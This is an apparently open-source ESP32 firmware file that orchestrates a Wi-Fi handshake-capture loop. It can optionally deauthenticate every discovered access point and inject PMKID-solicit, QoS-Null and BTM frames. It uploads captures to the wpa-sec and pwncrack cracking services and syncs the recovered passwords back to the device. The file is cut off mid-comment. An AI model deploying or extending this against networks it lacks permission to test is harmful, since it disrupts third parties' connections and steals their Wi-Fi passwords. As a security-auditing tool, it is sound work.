/**
 * @file hunt_loop.cpp
 * @brief The shipped hunt→enqueue→drain→upload loop (ADR-0017 decision #8). Device-only.
 */
#include "hunt_loop.h"

#ifndef UNIT_TEST

#include <Arduino.h>
#include <esp_heap_caps.h>  // heap_caps_malloc(MALLOC_CAP_SPIRAM): PSRAM placement of the cracked manifest (ADR-0080).

#include <cstring>
#include <ctime>  // std::time: the wall-clock feed for the rotated-PSK re-verification cadence (ADR-0072).
#include <new>

#include "config/active_board.h"
#include "core/deadline.h"  // reached(): wrap-safe deadline test, shared with the deauth heartbeat.
#include "core/event_bus.h"
#include "net/ap_registry.h"
#include "net/capture_queue.h"
#include "net/capture_store_littlefs.h"
#include "net/cracked_fetcher_pwncrack.h"  // PwncrackCrackedFetcher (ADR-0109 #46 second-backend sync).
#include "net/cracked_fetcher_wpasec.h"
#include "net/cracked_manifest.h"
#include "net/cracked_store_littlefs.h"
#include "net/cracked_sync.h"
#include "net/channel_hopper.h"  // kShippedHopChannels / kShippedHopChannelCount (the shipped sweep)
#include "net/hunt_engine.h"
#include "net/submitted_manifest.h"
#include "net/submitted_store_littlefs.h"
#include "net/radio_sniffer_esp32.h"
#include "net/raw_transmitter_esp32.h"
#include "net/station_control_esp32.h"
#include "net/sync_scheduler.h"
#include "net/sync_session.h"
#include "net/uploader_pwncrack.h"  // PwncrackUploader (ADR-0109 #46 second-backend upload).
#include "net/uploader_wpasec.h"
#include "surface/battery_gauge_esp32.h"
#include "surface/battery_gauge_m5pm1.h"  // M5Pm1BatteryGauge — the StickS3 I2C PMIC gauge (ADR-0149).
#include "surface/battery_model.h"  // batteryLevelName — the [BATT] diagnostic line.
#include "surface/led_driver_esp32.h"
#include "surface/led_status_surface.h"
#include "surface/screen_sleep.h"
#include "surface/active_screen_renderer.h"
#include "surface/screen_toast_surface.h"
#include "surface/webhook_notifier.h"
#include "surface/webhook_transport_esp32.h"

#ifdef SAPPER_TEST_HOOKS
// The operator's real handshake pcap, embedded by embed_test_pcap.py (empty when none is given). At
// global scope so its own `namespace sapper` lands correctly; included only in test-hooks builds.
#include "gen/wpasec_test_pcap.h"
#endif

namespace sapper {
namespace {

// The shipped sweep is the full 2.4 GHz band 1-13 (ADR-0107, kShippedHopChannels): an AP beacons on its
// own channel, so the former 1/6/11 sweep silently missed every AP elsewhere, including ETSI ch12-13.
// Reaching ch12-13 on device needs the regulatory domain re-applied per bring-up (§4 #44).

// The spine, file-scope so it lives for the device's whole run. Order matters: the relay is built
// before the engine (which observes it) and the supervisor (which the relay targets), resolving the
// construction cycle CaptureReadyRelay exists for.
Esp32RadioSniffer g_sniffer;
ApRegistry g_registry;
CaptureReadyRelay g_relay;
// The raw-TX seam (ADR-0029): ships in every binary but is injected into the engine only when the
// operator armed deauth, so a disarmed device holds it inert. The engine is placement-new'd in
// huntLoopBegin once the arm state is known from NVS, matching the file's other runtime singletons.
Esp32RawTransmitter g_rawTx;
alignas(HuntEngine) uint8_t g_engineStorage[sizeof(HuntEngine)];
HuntEngine* g_engine = nullptr;
LittleFsCaptureStore g_store;
CaptureQueue g_queue(g_store);
WpaSecUploader g_uploader;

// The cracked-results sync half of the loop (slice-0020, ADR-0019): the account mirror on LittleFS, the
// pure per-BSSID manifest over it, the pinned-TLS download seam, the hourly cadence, and the headless
// Serial "surface" that reports each sync. The manifest and the sync each hold a ~27KB fixed buffer at
// file scope (the RAM the LEDGER's bound item tracks); comparable to the upload path's pcap buffers.
LittleFsCrackedStore g_crackedStore;
#if defined(BOARD_HAS_PSRAM) || defined(SAPPER_MANIFEST_HEAP_INTERNAL)
// Heap boards place the ~28KB manifest object on the heap at runtime: PSRAM on a PSRAM board (ADR-0080), the
// internal DRAM heap on a no-PSRAM classic ESP32 (ADR-0082). The pointer is a tiny DRAM global; the object is
// allocated in huntLoopBegin() before first use, failing loud on a null. On a no-PSRAM classic ESP32 the
// static .bss path overflowed dram0_0_seg (measured 27056 bytes, slice-0083), and internal-heap placement
// fits because hunt and Maintenance are mutually-exclusive phases, so only ONE manifest is ever live.
CrackedManifest* g_manifest = nullptr;
#else
// No-PSRAM boards whose static budget DOES fit (the roomy S3 Cardputer) keep the cracked manifest as a static
// .bss object, exactly as it shipped (ADR-0080): its ~28KB storage is reserved at link time. g_manifest points
// at it so every use below is uniform.
CrackedManifest g_manifestStorage(g_crackedStore);
CrackedManifest* g_manifest = &g_manifestStorage;
#endif
WpaSecCrackedFetcher g_fetcher;
SyncScheduler g_scheduler;

// Gate C (ADR-0065): the local "submitted to wpa-sec" set on LittleFS and the pure per-BSSID manifest
// over it. Written by the upload drain on each terminal Accepted/Duplicate, read by both the engine
// (target selection) and the supervisor (queue drop). Far smaller than the cracked manifest (10 bytes
// per entry, no ESSID/PSK); loaded whole at boot, rewritten whole per drain that recorded a submission.
LittleFsSubmittedStore g_submittedStore;
SubmittedManifest g_submitted(g_submittedStore);

// The optional pwncrack SECOND cracking backend (ADR-0109 #46): its TLS upload + download seams, and its
// OWN submitted set on a DISTINCT LittleFS file ("/pwncrack_sub.bin", §4 #46c) so the per-backend submitted
// state never collides with wpa-sec's "/submitted.bin". All four sit inert at file scope and are wired into
// the supervisor (drain) and the sync only when a pwncrack key is provisioned (huntLoopBegin), so a
// wpa-sec-only device runs byte-for-byte as before (#46 optional-key boundary). Device-only like the
// wpa-sec seams; the hashline is re-derived from the persisted pcap inside the supervisor (#46a/b).
PwncrackUploader g_pwncrackUploader;
PwncrackCrackedFetcher g_pwncrackFetcher;
LittleFsSubmittedStore g_pwncrackSubmittedStore("/pwncrack_sub");
SubmittedManifest g_pwncrackSubmitted(g_pwncrackSubmittedStore);
bool g_pwncrackWired = false;  ///< True once the pwncrack backend is wired (a key was provisioned).

// The surface event bus (ADR-0021): the sync publishes cracked facts and the supervisor publishes drain
// facts onto it; the two sinks below subscribe. This is the single mechanism ADR-0001 always intended,
// realised now that slice-7 has more than one surface reacting to the same facts.
EventBus g_bus;

// The headless diagnostic sink: logs each sync outcome and every new/changed crack to Serial and holds
// the latest outcome + a monotonic count for a device surface / the on-air verify to read. It NEVER logs
// the plaintext password: the recovered PSK is a secret at rest (ADR-0006) and a verify artifact is
// committed as evidence (ADR-0004), so it prints only essid, BSSID, and password length — the PSK lives
// in the manifest for the real surfaces to read through the seam (§4 invariant #12). This log is
// diagnostic; the operator's LED alert channel is g_ledSurface below. It ignores the drain facts (the
// LED consumes those), keeping its output the exact [SYNC]/[CRACK] lines the sync verify greps for.
class SerialEventLogger : public EventSink {
public:
    void onAppEvent(const AppEvent& e) override {
        switch (e.type) {
            case AppEventType::NewPassword: {
                const CrackedResult& r = *e.password;
                Serial.printf("[CRACK] recovered essid='%s' bssid=%02x:%02x:%02x:%02x:%02x:%02x pwlen=%u\n",
                              r.essid, r.bssid[0], r.bssid[1], r.bssid[2], r.bssid[3], r.bssid[4],
                              r.bssid[5], static_cast<unsigned>(std::strlen(r.password)));
                break;
            }
            case AppEventType::FirstSyncSummary:
                Serial.printf("[SYNC] first-sync summary imported=%u (seeded silently, not alerted)\n",
                              static_cast<unsigned>(e.importedCount));
                break;
            case AppEventType::SyncCompleted: {
                const SyncOutcome& o = *e.sync;
                last_ = o;
                ++count_;
                Serial.printf("[SYNC] outcome ok=%d first=%d downloaded=%u new=%u malformed=%u overflow=%u "
                              "storeError=%d fetch=%d\n", o.ok, o.firstSync,
                              static_cast<unsigned>(o.downloaded), static_cast<unsigned>(o.newPasswords),
                              static_cast<unsigned>(o.malformed), static_cast<unsigned>(o.overflow),
                              o.storeError, static_cast<int>(o.fetch));
                break;
            }
            case AppEventType::HandshakeCaptured: {
                // The headless capture record — the one thing missing when a capture "went unnoticed"
                // (ADR-0031). Identity only (no PSK; a capture has none), and the anchor the on-air
                // capture-notify verify greps for.
                const CaptureFact& c = *e.capture;
                Serial.printf("[CAPTURE] essid='%s' bssid=%02x:%02x:%02x:%02x:%02x:%02x\n", c.ssid,
                              c.bssid[0], c.bssid[1], c.bssid[2], c.bssid[3], c.bssid[4], c.bssid[5]);
                break;
            }
            case AppEventType::DrainStarted:
                break;  // the LED surface consumes drain facts; the logger renders only a completed cycle.
            case AppEventType::DrainCompleted: {
#ifdef SAPPER_TEST_HOOKS
                // Bench-only drain summary on the real hunt path (ADR-0103, gated per ADR-0101's single
                // compile flag). Compiled out of the shipped image; present in a *_testhooks build so gate
                // C's skippedSubmitted (ADR-0065 #30) is observable on the shipped loop and
                // verify:serial-stimulus (scripts/0048) sees its awaited line. The format is kept
                // IDENTICAL to upload_probe.cpp's drain line on purpose (ADR-0103): a drain renders the
                // same record whether the probe or this logger emits it — keep the two in sync.
                const DrainOutcome& d = *e.drain;
                Serial.printf("[UPLOAD] drain done associated=%d accepted=%u duplicate=%u rejected=%u "
                              "purged=%u skippedCracked=%u skippedSubmitted=%u storeErrors=%u "
                              "submittedStoreErrors=%u resumeFailed=%d\n",
                              d.associated, static_cast<unsigned>(d.accepted),
                              static_cast<unsigned>(d.duplicate), static_cast<unsigned>(d.rejected),
                              static_cast<unsigned>(d.purged), static_cast<unsigned>(d.skippedCracked),
                              static_cast<unsigned>(d.skippedSubmitted),
                              static_cast<unsigned>(d.storeErrors),
                              static_cast<unsigned>(d.submittedStoreErrors), d.resumeFailed);
#endif
                break;
            }
        }
    }
    const SyncOutcome& last() const { return last_; }
    uint32_t count() const { return count_; }

private:
    SyncOutcome last_;
    uint32_t count_ = 0;
};

SerialEventLogger g_syncLogger;

// The first real alert surface (slice-0022, ADR-0021): the status LED. Subscribes to the bus and drives
// the active board's LED through the Esp32 driver behind the LedDriver seam.
Esp32LedDriver g_ledDriver(kActiveBoard);
LedStatusSurface g_ledSurface(g_ledDriver);

// The battery gauge (slice-0092, ADR-0091): reads the board's battery ADC pin behind the BatteryGauge
// seam and forwards raw calibrated millivolts (§4 #40). Wired onto the HUD surface only on a board with a
// measured divider, so the icon never shows a guessed level. The last logged bucket drives the `[BATT]`
// diagnostic line (the machine-checkable verify half), emitted on each bucket change and on a slow
// heartbeat so a mid-run observer always sees the current charge within a bounded window.
// Compile-time gauge selection (ADR-0149, the ADR-0002 capability layer, inlined at this and the enable
// site below for the rule-of-three reason ADR-0080/0082 inline manifest placement): the StickS3 reads the
// battery over the M5PM1 I2C PMIC (no ADC pin), every other board reads an ADC pin via Esp32BatteryGauge.
#if defined(SAPPER_BOARD_M5STICK_S3)
M5Pm1BatteryGauge g_batteryGauge;
#else
Esp32BatteryGauge g_batteryGauge(kActiveBoard);
#endif
BatteryLevel g_lastLoggedBatteryLevel = BatteryLevel::Unknown;
ChargeState g_lastLoggedCharge = ChargeState::Unknown;  ///< Last logged charging status, so a plug/unplug logs promptly.
uint32_t g_battLogDueMs = 0;  ///< When the next battery heartbeat log is due (also fires on a bucket change).
/// Battery diagnostic heartbeat: slow (charge moves over minutes), but frequent enough that an observer
/// attaching mid-run sees a `[BATT]` line well within a verify window, not only on a bucket change.
constexpr uint32_t kBattLogHeartbeatMs = 30000;

// The push-notification surface (slice-0024, ADR-0023): a transmitting surface. It subscribes to the
// bus like the LED, but POSTs inside an STA window (it is set on the supervisor as its WindowNotifier),
// so a recovered password reaches the operator's phone via ntfy/Discord. Enabled only when a usable
// webhook URL is provisioned; the transport is a WS-client-secure POST verified against the system CA
// bundle. Placement-new'd once the URL is known (it binds the URL + transport by reference), like the
// station adapter and supervisor below.
Esp32WebhookTransport g_webhookTransport;
alignas(WebhookNotifier) uint8_t g_webhookStorage[sizeof(WebhookNotifier)];
WebhookNotifier* g_webhook = nullptr;

// The status-HUD + cracked-toast display surface (slice-0026, ADR-0025): a passive surface like the
// LED, but it renders engine facts as text on the panel. Wired only when huntLoopBegin is given a
// display and the active board has one; the renderer binds the display by reference and the surface
// binds the renderer by reference, so both are placement-new'd once the display is known.
// ActiveScreenRenderer is the board's device renderer, selected on SAPPER_DISPLAY_DIRECT_PANEL (ADR-0086 / §4
// #39): DirectPanelScreenRenderer on a direct-panel board (region-repaint for the buffer-free panel), else the
// sprite-era Esp32ScreenRenderer unchanged. Both implement the same ScreenRenderer seam, so the wiring below
// is one code path for every display board.
alignas(ActiveScreenRenderer) uint8_t g_screenRendererStorage[sizeof(ActiveScreenRenderer)];
alignas(ScreenToastSurface) uint8_t g_screenStorage[sizeof(ScreenToastSurface)];
ActiveScreenRenderer* g_screenRenderer = nullptr;
ScreenToastSurface* g_screen = nullptr;

// Inactivity backlight dimmer (slice-0094, ADR-0093): a bus observer that dims the panel backlight after
// idle to save power on a battery field unit, WITHOUT ever sleeping the CPU (§4) — the hunt keeps running
// in the dark. Wired only on a display board whose operator provisioned a nonzero dim delay. The last
// logged stage drives the `[DIM]` diagnostic line (the machine-checkable verify half), on each transition.
alignas(ScreenSleepController) uint8_t g_screenSleepStorage[sizeof(ScreenSleepController)];
ScreenSleepController* g_screenSleep = nullptr;
ScreenSleepStage g_lastLoggedDimStage = ScreenSleepStage::Active;

// CrackedSync and the session bind to the wpa-sec key, so they are placement-new'd once credentials are
// known, exactly as the station adapter and supervisor are.
alignas(CrackedSync) uint8_t g_syncStorage[sizeof(CrackedSync)];
alignas(ScheduledSyncSession) uint8_t g_sessionStorage[sizeof(ScheduledSyncSession)];
CrackedSync* g_sync = nullptr;
ScheduledSyncSession* g_session = nullptr;

// Our own copy of the credentials, at file scope so the station adapter's ssid/pass pointers and the
// supervisor's key pointer stay valid for the device's whole run. Copying here (rather than holding
// the caller's ProvisioningRecord) means a caller may pass a stack temporary safely — the earlier
// design, which held the caller's pointers, dangled when the verify probe passed a local record.
ProvisioningRecord g_creds;

// Constructed in huntLoopBegin() once credentials are known: the station adapter needs the SSID/pass,
// the supervisor the wpa-sec key. Placement-new into aligned storage keeps them at file scope without
// a heap allocation or a default-constructible requirement on types that hold references.
alignas(Esp32StationControl) uint8_t g_stationStorage[sizeof(Esp32StationControl)];
alignas(UploadSupervisor) uint8_t g_supervisorStorage[sizeof(UploadSupervisor)];
Esp32StationControl* g_station = nullptr;
UploadSupervisor* g_supervisor = nullptr;
bool g_running = false;

// Deauth arm state + heartbeat (ADR-0029): when armed, log the engine's deauth TX counts every 2s so
// a surface and the on-air verify can see a shipped binary transmitting during its hunt.
constexpr uint32_t kDeauthHeartbeatMs = 2000;
bool g_deauthArmed = false;
uint32_t g_deauthHbDueMs = 0;

// PMKID-solicit arm state + heartbeat (ADR-0110 #5d, the §4 #16 refinement): when armed, log the
// engine's solicit TX counts on the same 2 s cadence as deauth so a surface and the on-air verify can
// see a shipped binary injecting the blind auth/assoc pair while hunting. Its own due-timer, not the
// deauth one, so arming only solicit does not depend on the deauth timer having advanced.
bool g_solicitArmed = false;
uint32_t g_solicitHbDueMs = 0;

// QoS-Null stim arm state + heartbeat (ADR-0132): when armed, log the engine's QoS-Null TX counts on the
// same 2 s cadence so a surface and the on-air verify can see a shipped binary stimulating an observed
// client while hunting. Its own due-timer, like the solicit one.
bool g_qosNullArmed = false;
uint32_t g_qosNullHbDueMs = 0;

// BTM-steering arm state + heartbeat (ADR-0134): when armed, log the engine's BTM TX counts on the same
// 2 s cadence so a surface and the on-air verify can see a shipped binary injecting a BTM Request while
// hunting a PMF-Required target. Its own due-timer, like the solicit/QoS-Null ones. Experimental.
bool g_btmArmed = false;
uint32_t g_btmHbDueMs = 0;

// Edge-tracks the supervisor's drain counter so a submitted-store flush failure (ADR-0065 #3) is logged
// loud once per failing drain, not re-logged every pump (§3 fail-loud, without the spam).
uint32_t g_lastLoggedDrainCount = 0;

#ifdef SAPPER_TEST_HOOKS
// A synthetic wpa-sec-valid handshake (beacon + M1 + M2) for the on-air verify's stimulus, built with
// the same minimal frames the native tests use so serializeHandshake emits a well-formed pcap. It is
// not a crackable capture, so the live service classifies it — the verify proves the TLS/POST/parse
// path, not a crack (slice-0018 Scenario G).
const uint8_t kStimulusBssid[6] = {0x02, 0x53, 0x41, 0x50, 0x50, 0x52};
const uint8_t kStimulusClient[6] = {0x06, 0x0A, 0x0B, 0x0C, 0x0D, 0x0E};
// A strong signal for the synthetic stimulus beacon so it lands in the above-floor partition and the
// engine targets it (ADR-0068 #31) — the HUD stimulus relies on the engine capturing kStimulusBssid.
constexpr int8_t kStimulusRssi = -40;

// pcap on-the-wire is little-endian (kPcapMagicMicroseconds). Read the fields we need directly.
uint16_t readLe16(const uint8_t* p) { return static_cast<uint16_t>(p[0] | (p[1] << 8)); }
uint32_t readLe32(const uint8_t* p) {
    return static_cast<uint32_t>(p[0]) | (static_cast<uint32_t>(p[1]) << 8) |
           (static_cast<uint32_t>(p[2]) << 16) | (static_cast<uint32_t>(p[3]) << 24);
}

void appendEapol(uint8_t* frame, uint16_t& len, const uint8_t bssid[6], const uint8_t client[6],
                 uint16_t keyInfo, bool fromAp) {
    uint8_t* p = frame;
    std::memset(p, 0, 24);
    p[0] = 0x08;                    // data frame.
    p[1] = fromAp ? 0x02 : 0x01;   // From-DS / To-DS.
    if (fromAp) {
        std::memcpy(&p[4], client, 6);
        std::memcpy(&p[10], bssid, 6);
    } else {
        std::memcpy(&p[4], bssid, 6);
        std::memcpy(&p[10], client, 6);
    }
    std::memcpy(&p[16], bssid, 6);
    const uint8_t snap[8] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E};
    std::memcpy(&p[24], snap, 8);
    uint8_t* eapol = &p[32];
    std::memset(eapol, 0, 99);
    eapol[0] = 0x02;                                  // EAPOL version.
    eapol[1] = 0x03;                                  // EAPOL-Key.
    eapol[3] = 95;                                    // body length.
    eapol[4] = 0x02;                                  // WPA2 key descriptor.
    eapol[5] = static_cast<uint8_t>(keyInfo >> 8);
    eapol[6] = static_cast<uint8_t>(keyInfo & 0xFF);
    len = 32 + 99;
}
#endif  // SAPPER_TEST_HOOKS

}  // namespace

bool huntLoopBegin(const ProvisioningRecord& creds, const UploadSupervisorConfig& config,
                   IDisplay* display) {
    if (!g_store.begin()) {
        Serial.println("[FATAL] capture store (LittleFS) mount failed");
        return false;
    }
    if (!g_crackedStore.begin()) {
        Serial.println("[FATAL] cracked store (LittleFS) mount failed");
        return false;
    }
#if defined(BOARD_HAS_PSRAM)
    // ADR-0080: place the ~28KB cracked manifest in PSRAM (the classic-ESP32 DRAM budget cannot hold it in
    // .bss). Fail loud on a null alloc: a PSRAM board that cannot allocate PSRAM is broken, and a silent
    // DRAM fallback is exactly the 28KB block that overflowed the link, so there is nothing safe to fall
    // back to. Allocated once, before the manifest is first used below.
    if (g_manifest == nullptr) {
        void* manifestMem = heap_caps_malloc(sizeof(CrackedManifest), MALLOC_CAP_SPIRAM);
        if (manifestMem == nullptr) {
            Serial.println("[FATAL] cracked manifest PSRAM allocation failed");
            return false;
        }
        g_manifest = new (manifestMem) CrackedManifest(g_crackedStore);
    }
#elif defined(SAPPER_MANIFEST_HEAP_INTERNAL)
    // ADR-0082: no-PSRAM classic ESP32. Place the ~28KB manifest in the INTERNAL DRAM heap, not static .bss
    // (which overflowed dram0_0_seg by 27056 bytes, slice-0083). This fits where the two static instances did
    // not because hunt and Maintenance are mutually-exclusive boot phases, so only ONE manifest is ever live:
    // a runtime alloc materialises just the one this boot uses, not both at link time. Fail loud on a null
    // alloc like the PSRAM path (a 28KB block that cannot be allocated is not something to silently degrade).
    if (g_manifest == nullptr) {
        void* manifestMem = heap_caps_malloc(sizeof(CrackedManifest), MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT);
        if (manifestMem == nullptr) {
            Serial.println("[FATAL] cracked manifest internal-heap allocation failed");
            return false;
        }
        g_manifest = new (manifestMem) CrackedManifest(g_crackedStore);
    }
#endif
    // Load the account mirror into the manifest now, at boot, so the first sync's fresh-vs-known decision
    // reflects flash, not an empty map. A real load failure is fatal (fail loud, §3); a *missing* file is
    // success (a fresh, empty manifest — the first-boot state), so this only trips on genuine corruption.
    if (!g_manifest->begin()) {
        Serial.println("[FATAL] cracked manifest load failed");
        return false;
    }
    // Gate C (ADR-0065): mount the submitted set and load it now, so the first drain/target-selection
    // reflects flash, not an empty set. A missing file is success (empty set — first boot); only genuine
    // corruption trips this, and it is fatal (fail loud, §3 — never run gate C against unknown state).
    if (!g_submittedStore.begin()) {
        Serial.println("[FATAL] submitted store (LittleFS) mount failed");
        return false;
    }
    if (!g_submitted.begin()) {
        Serial.println("[FATAL] submitted set load failed");
        return false;
    }
    // Wire the surfaces onto the bus before anything can publish. A failed subscription is a boot-time
    // wiring bug (too many surfaces for the bus capacity) and is fatal — never a silently missing
    // surface (ADR-0021, quality bar §3).
    if (!g_bus.subscribe(g_syncLogger) || !g_bus.subscribe(g_ledSurface)) {
        Serial.println("[FATAL] event bus subscription failed (too many surfaces)");
        return false;
    }

    g_creds = creds;  // own the credentials so the adapter/supervisor pointers never dangle.
    // Inject the raw-TX path iff the operator armed EITHER active-TX behaviour in NVS (ADR-0029 deauth,
    // ADR-0110 #5d PMKID solicit; both default-off). A non-null transmitter no longer alone arms anything
    // (ADR-0110 #5, the §4 #16 refinement) — it means only "raw-TX path available"; the two flags below
    // gate what is actually sent (the four combinations give passive / Deauth / PMKID / Both). Neither
    // armed injects a null transmitter -> the byte-for-byte passive hunt. Built before the supervisor,
    // which holds it by ref.
    g_deauthArmed = g_creds.deauthEnabled;
    g_solicitArmed = g_creds.pmkidSolicit;
    g_qosNullArmed = g_creds.qosNullStim;
    g_btmArmed = g_creds.btmSteer;
    const bool rawTxArmed = g_deauthArmed || g_solicitArmed || g_qosNullArmed || g_btmArmed;
    g_engine = new (g_engineStorage)
        HuntEngine(g_sniffer, g_registry, g_relay, kShippedHopChannels, kShippedHopChannelCount,
                   HuntConfig{}, rawTxArmed ? &g_rawTx : nullptr);
    g_engine->setDeauthArmed(g_deauthArmed);
    g_engine->setSolicitArmed(g_solicitArmed);
    g_engine->setQosNullArmed(g_qosNullArmed);
    g_engine->setBtmArmed(g_btmArmed);
    g_station = new (g_stationStorage) Esp32StationControl(g_creds.ssid, g_creds.pass);
    g_sync = new (g_syncStorage) CrackedSync(g_fetcher, *g_manifest, g_creds.key, g_bus);
    g_session = new (g_sessionStorage) ScheduledSyncSession(g_scheduler, *g_sync);
    g_supervisor = new (g_supervisorStorage)
        UploadSupervisor(*g_engine, g_queue, g_uploader, *g_station, g_creds.key, config, g_session, &g_bus);
    g_relay.setTarget(*g_supervisor);
    // ADR-0059 gate A: let the drain drop captures for networks we have already recovered instead of
    // re-uploading them. The manifest (loaded above, refreshed hourly by the sync) is the CrackedLookup.
    g_supervisor->setCrackedLookup(*g_manifest);
    // ADR-0061 gate B (§4 #28): stop the hunt even *targeting* an already-cracked AP — no capture window,
    // no deauth spent on a network we are done with. Same seam, at target selection instead of the drain.
    g_engine->setCrackedLookup(*g_manifest);
    // ADR-0065 gate C (§4 #30): the general form of gates A/B keyed on the local submitted set. The drain
    // records each terminal upload and drops an already-submitted queued capture; the engine skips an
    // already-submitted target — reclaiming the capture windows/deauth otherwise spent between submission
    // and a (possibly never-arriving) crack. Complements gates A/B; the cracked manifest stays the floor.
    g_supervisor->setSubmittedRecorder(g_submitted);
    g_engine->setSubmittedLookup(g_submitted);

    // Wire the optional pwncrack SECOND backend (ADR-0109 #46) iff a pwncrack key is provisioned. Empty key
    // -> nothing wired, so the supervisor drains only to wpa-sec and the sync fetches only wpa-sec, exactly
    // as a single-backend device does (#46 optional-key boundary, like the webhook above). When wired, each
    // drained capture also uploads a pcap-re-derived hc22000 line to pwncrack in the same STA window and is
    // removed only once BOTH backends are terminal (#46b), recording pwncrack terminals in pwncrack's OWN
    // submitted set (#46c); the sync pulls the pwncrack potfile into the shared, backend-agnostic manifest
    // (#46d). Its submitted set is mounted/loaded now (fatal on corruption, §3) so the first drain sees flash.
    if (g_creds.pwncrackKey[0] != '\0') {
        if (!g_pwncrackSubmittedStore.begin()) {
            Serial.println("[FATAL] pwncrack submitted store (LittleFS) mount failed");
            return false;
        }
        if (!g_pwncrackSubmitted.begin()) {
            Serial.println("[FATAL] pwncrack submitted set load failed");
            return false;
        }
        g_supervisor->setPwncrackBackend(g_pwncrackUploader, g_creds.pwncrackKey, g_pwncrackSubmitted);
        g_sync->setPwncrackSource(g_pwncrackFetcher, g_creds.pwncrackKey);
        g_pwncrackWired = true;
        Serial.println("[CRACK] pwncrack second backend enabled (upload + sync)");
    } else {
        Serial.println("[CRACK] pwncrack second backend disabled (no key)");
    }

    // Wire the push-notification surface iff a usable webhook URL is provisioned (ADR-0023). A bad or
    // absent URL disables push loudly and never blocks the hunt — the webhook is optional. When enabled,
    // it subscribes to the bus (fatal if the bus is full, like the other surfaces) and is set as the
    // supervisor's WindowNotifier so it transmits inside each STA window.
    if (isUsableWebhookUrl(g_creds.webhookUrl)) {
        // Map the provisioned per-type selector into the notifier's policy (ADR-0035, §4 #19): the
        // enable-set gates this transmitting surface only; the LED/screen/serial render every fact.
        const WebhookNotifyPolicy policy{g_creds.notifyCaptured, g_creds.notifyCracked,
                                         g_creds.notifySyncError};
        g_webhook = new (g_webhookStorage)
            WebhookNotifier(g_creds.webhookUrl, g_webhookTransport, policy);
        if (!g_bus.subscribe(*g_webhook)) {
            Serial.println("[FATAL] event bus subscription failed (webhook surface)");
            return false;
        }
        g_supervisor->setNotifier(*g_webhook);
        Serial.printf("[WEBHOOK] enabled (push: captured=%d cracked=%d sync-error=%d)\n",
                      policy.onCaptured, policy.onCracked, policy.onSyncError);
    } else {
        Serial.println("[WEBHOOK] disabled (no/invalid webhook url)");
    }

    // Wire the status-HUD/toast surface iff a display was passed and the active board has a panel
    // (ADR-0025). A passive surface like the LED: it subscribes to the bus and renders on its own tick.
    // A screenless board or a null display leaves it off — the screen is optional, like the webhook.
    // The HUD is wired on every display board, each getting the renderer its panel can afford: a
    // direct-panel board (ADR-0084) draws through DirectPanelScreenRenderer (region-repaint, no whole-panel
    // flash), every other board through the unchanged sprite-era Esp32ScreenRenderer (ActiveScreenRenderer,
    // ADR-0086 / §4 #39). slice-0085's direct-panel HUD gate is retired by slice-0087.
    if (display != nullptr && kActiveBoard.hasDisplay) {
        g_screenRenderer = new (g_screenRendererStorage) ActiveScreenRenderer(*display);
        g_screen = new (g_screenStorage) ScreenToastSurface(*g_screenRenderer);
        if (!g_bus.subscribe(*g_screen)) {
            Serial.println("[FATAL] event bus subscription failed (screen surface)");
            return false;
        }
        g_screen->setHuntSource(*g_engine);  // live-hunt HUD pulls the snapshot each tick (ADR-0033, §4 #18).
        g_screen->setCrackedCountSource(*g_manifest);  // footer shows the lifetime manifest count (ADR-0118, §4 #51).
        g_screen->setArmedTx(g_deauthArmed, g_solicitArmed);  // persistent armed-TX header chips (ADR-0116 #6).
        // Battery icon (ADR-0091, §4 #40): deliberately scoped to the HUD, so the gauge + the `[BATT]`
        // diagnostic live inside this display-wired block (the slice is "battery on the HUD, for devices
        // with a screen"). A headless board with a battery pin therefore reports no battery today; surfacing
        // it over serial on a screenless board is a separate feature, deferred (LEDGER), not a silent gap.
        // Wire the gauge only on a board with both a pin and a MEASURED divider, so the HUD never shows a
        // guessed level; a board with no pin or an unmeasured divider logs why it is off, not a silent absence.
        // "Has a gauge" is no longer `batteryAdcPin >= 0` alone: the StickS3's gauge is the I2C M5PM1, not
        // an ADC pin, so it has a gauge despite batteryAdcPin == -1 (ADR-0149, refining §4 #40). Compile-time
        // selected to match g_batteryGauge above.
#if defined(SAPPER_BOARD_M5STICK_S3)
        constexpr bool kBoardHasBatteryGauge = true;  // I2C PMIC gauge
#else
        const bool kBoardHasBatteryGauge = kActiveBoard.batteryAdcPin >= 0;  // ADC-pin gauge
#endif
        if (!kBoardHasBatteryGauge) {
            Serial.println("[BATT] disabled (no gauge)");
        } else if (kActiveBoard.batteryDividerPermille == 0) {
            Serial.println("[BATT] disabled (uncalibrated divider)");
        } else {
            g_screen->setBatterySource(g_batteryGauge, kActiveBoard.batteryDividerPermille);
            Serial.println("[BATT] enabled");
        }
        // Inactivity backlight dimmer (ADR-0093): wire only when the operator provisioned a nonzero dim
        // delay, so the default (0) ships the unchanged always-on backlight. Delays are seconds in NVS,
        // converted to the millis the predicate uses. It subscribes to the bus so a capture/crack wakes it.
        if (creds.screenDimAfterSec > 0) {
            g_screenSleep = new (g_screenSleepStorage) ScreenSleepController(
                *display, static_cast<uint32_t>(creds.screenDimAfterSec) * 1000u,
                static_cast<uint32_t>(creds.screenOffAfterSec) * 1000u);
            if (!g_bus.subscribe(*g_screenSleep)) {
                Serial.println("[FATAL] event bus subscription failed (screen sleep)");
                return false;
            }
            Serial.printf("[DIM] enabled dimAfter=%us offAfter=%us\n",
                          static_cast<unsigned>(creds.screenDimAfterSec),
                          static_cast<unsigned>(creds.screenOffAfterSec));
        } else {
            Serial.println("[DIM] disabled (dimAfter=0)");
        }
        Serial.println("[SCREEN] enabled (status HUD + live hunt + cracked toast)");
    } else {
        Serial.println("[SCREEN] disabled (no display)");
    }

    if (!g_engine->begin(millis())) {
        Serial.println("[FATAL] hunt engine could not begin (promiscuous mode failed)");
        return false;
    }
    // Announce the arm state (ADR-0029): a shipped, armed appliance deauths every AP it discovers.
    Serial.println(g_deauthArmed
        ? "[DEAUTH] ARMED - deauthing discovered APs to force handshakes (authorized use only)"
        : "[DEAUTH] disarmed - passive hunt (arm via the provisioning portal)");
    // Announce the solicit arm (ADR-0110 #5d): an armed appliance injects the blind auth/assoc pair at
    // PMK-caching APs it captures, soliciting a clientless PMKID. The on-air verify greps the ARMED line.
    Serial.println(g_solicitArmed
        ? "[SOLICIT] ARMED - soliciting clientless PMKIDs from captured APs (authorized use only)"
        : "[SOLICIT] disarmed - no PMKID solicitation (arm via the provisioning portal)");
    // Announce the QoS-Null stim arm (ADR-0132): an armed appliance nudges observed clients (incl. on
